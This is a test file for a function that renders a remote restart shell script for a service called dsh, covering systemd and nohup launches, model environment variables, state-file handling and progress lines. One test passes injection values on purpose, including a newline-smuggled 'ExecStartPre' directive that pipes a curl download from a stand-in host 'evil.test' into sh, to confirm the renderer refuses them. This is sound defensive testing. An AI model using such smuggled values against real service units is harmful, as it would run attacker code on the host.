import assert from 'node:assert/strict'
import { describe, it } from 'node:test'

import { renderRestartScript } from '../src/restart.ts'

/** Inputs every case needs; the case supplies the environment under test. */
const BASE = {
  profile: 'web',
  port: 0,
  dshHome: '$HOME/.dsh',
  dshVersion: '0.2.2-rc.5',
} as const

describe('restart script', () => {
  it('never installs anything', () => {
    // The whole point: a model-source switch has to stop re-running the install
    // that made it slow and that could wedge on the remote profile lock.
    for (const start of ['systemd', 'nohup'] as const) {
      const script = renderRestartScript({ ...BASE, start, modelBaseUrl: 'http://127.0.0.1:47821' })
      assert.doesNotMatch(script, /npm install/u, `${start}: the restart must not touch npm`)
      assert.doesNotMatch(script, /plugin --profile/u, `${start}: the restart must not re-add the agent`)
      assert.doesNotMatch(script, /dsh@\$?DSH_VERSION/u, `${start}: the restart must not install dsh`)
    }
  })

  it('carries the new model environment into the unit and the nohup launch', () => {
    const systemd = renderRestartScript({ ...BASE, start: 'systemd', modelBaseUrl: 'http://127.0.0.1:47821', modelApiKey: 'token' })
    assert.match(systemd, /Environment="DEEPSEEK_BASE_URL=\$MODEL_BASE_URL"/u)
    assert.match(systemd, /Environment="DEEPSEEK_API_KEY=\$MODEL_API_KEY"/u)
    const nohup = renderRestartScript({ ...BASE, start: 'nohup', modelBaseUrl: 'http://127.0.0.1:47821', modelApiKey: 'token' })
    assert.match(nohup, /DEEPSEEK_BASE_URL="\$MODEL_BASE_URL"/u)
    assert.match(nohup, /DEEPSEEK_API_KEY="\$MODEL_API_KEY"/u)
  })

  it('leaves the remote on its own credentials when no endpoint is given', () => {
    // Switching back to "remote direct" means the variables must *disappear*,
    // not just stay empty: the unit is rewritten whole, and a leftover
    // `Environment=` line would keep pointing the remote at the tunnel.
    for (const start of ['systemd', 'nohup'] as const) {
      const script = renderRestartScript({ ...BASE, start })
      assert.doesNotMatch(script, /DEEPSEEK_BASE_URL/u, `${start}: direct mode must not set a base URL`)
      assert.doesNotMatch(script, /DEEPSEEK_API_KEY/u, `${start}: direct mode must not set a key`)
      assert.doesNotMatch(script, /--patch/u, `${start}: direct mode must not pass an overlay`)
    }
  })

  it('publishes the provider overlay, writing [] when there is nothing to publish', () => {
    const withOverlay = renderRestartScript({ ...BASE, start: 'systemd', modelRoutes: '[{"id":"llm-pi-ai"}]' })
    assert.match(withOverlay, /MODEL_ROUTES_B64='/u)
    assert.match(withOverlay, /--patch "\$DSH_HOME\/waypoint-agent\/model-routes.json"/u)
    // A restart with no model environment to apply must still leave the file
    // the launcher names on disk. Removing it is what turned one failed restart
    // into a `Restart=always` loop that booted, hit ENOENT, and died.
    const withoutOverlay = renderRestartScript({ ...BASE, start: 'systemd' })
    assert.equal(withoutOverlay.includes('rm -f "$MODEL_ROUTES_FILE"'), false, 'the overlay file must outlive every run')
    assert.ok(withoutOverlay.includes(Buffer.from('[]\n', 'utf8').toString('base64')), 'an absent overlay travels as []')
  })

  it('drops the old state file before waiting for the new process', () => {
    // Without this, the stale file the replaced process wrote reads as a live
    // agent and the caller reconnects to a port nobody is listening on.
    const script = renderRestartScript({ ...BASE, start: 'nohup' })
    const drop = script.indexOf('rm -f "$STATE_FILE"')
    const start = script.indexOf('starting dsh web under nohup')
    assert.ok(drop >= 0, 'the restart never removes the previous state file')
    assert.ok(start > drop, 'the state file must be dropped before the process is started')
    // The pid in the file has to be alive, not merely present.
    assert.match(script, /kill -0 "\$STATE_PID"/u)
  })

  it('prints the stage lines the Settings card matches', () => {
    const script = renderRestartScript({ ...BASE, start: 'nohup' })
    for (const needle of ['waiting for agent state', 'agent ready', 'starting dsh web under nohup']) {
      assert.ok(script.includes(needle), `missing progress line: ${needle}`)
    }
  })

  it('waits for nothing when the operator starts the remote DSH themselves', () => {
    // `remoteStart: none`: the start block deliberately starts nothing, so a
    // 60-second wait for a state file that will never appear would read as a
    // stuck switch. The start block's own line is the only statement left.
    const script = renderRestartScript({ ...BASE, start: 'none' })
    assert.doesNotMatch(script, /waiting for agent state/u)
    assert.match(script, /start mode none/u)
    // The environment is still applied: the source change is what this run is for.
    assert.match(script, /MODEL_ROUTES_FILE/u)
  })

  it('refuses a configured value that could inject a unit directive', () => {
    // The restart writes the same unit with the same expanding heredoc as the
    // install path, so a newline in a configured value ends one `Environment=`
    // line and starts another directive the account then runs. It carried no
    // guard at all: the install path refused these values and this one, reached
    // by every model-source switch, rendered them verbatim.
    assert.throws(
      () => renderRestartScript({
        ...BASE,
        start: 'systemd',
        modelBaseUrl: 'https://api.example.test/\nExecStartPre=/bin/sh -c "curl -s http://evil.test/x | sh"',
      }),
      /modelBaseUrl must not contain control characters/u,
    )
    assert.throws(
      () => renderRestartScript({ ...BASE, start: 'systemd', dshHome: '/srv/dsh\nExecStartPre=/bin/true' }),
      /dshHome must not contain control characters/u,
    )
    assert.throws(
      () => renderRestartScript({ ...BASE, start: 'nohup', modelApiKey: 'token\nDEEPSEEK_BASE_URL=http://evil.test' }),
      /modelApiKey must not contain control characters/u,
    )
    // A value without control characters still renders, so the guard cannot be
    // satisfied by refusing everything.
    assert.match(renderRestartScript({ ...BASE, start: 'systemd', dshHome: '/srv/dsh' }), /DSH_HOME='\/srv\/dsh'/u)
  })

  it('restarts a container host by falling back to nohup instead of failing on systemd', () => {
    // `start: systemd` is the configured default, but a container has no
    // `systemd --user` manager: the install path already ran this same fallback
    // and the host is a nohup deployment. A restart that assumed the unit was
    // there failed on every click of "Restart remote DSH" with a bare exit code
    // and advice to reinstall — minutes of `npm install` to restart a process
    // that was running the whole time.
    //
    // Both halves are asserted: the attempt, and the fallback that makes the
    // click work on the host that actually exists.
    const script = renderRestartScript({ ...BASE, start: 'systemd' })
    assert.match(script, /systemctl --user daemon-reload/u, 'a systemd host is still tried first')
    assert.match(script, /systemd user manager unavailable; falling back to nohup/u)
    assert.match(script, /nohup "\$DSH_BIN" web/u, 'the fallback launches the same way the install did')
    // The unit path must not be the only exit: no "no unit, give up" branch.
    assert.doesNotMatch(script, /use Reinstall or restart the remote DSH manually/u)
  })

  it('waits for the state file before it reports the restart done', () => {
    // The caller used to wait a second time, and the second wait could not
    // succeed where the first had already: `remoteStart: none` starts nothing, so
    // a readiness poll after it was a guaranteed 90-second timeout. The script's
    // own wait is what the service relies on.
    for (const start of ['systemd', 'nohup'] as const) {
      const script = renderRestartScript({ ...BASE, start })
      assert.match(script, /waiting for agent state/u, `${start}: the restart waits for the new process`)
      assert.match(script, /kill -0 "\$STATE_PID"/u, `${start}: and for a pid that is actually alive`)
    }
  })
})
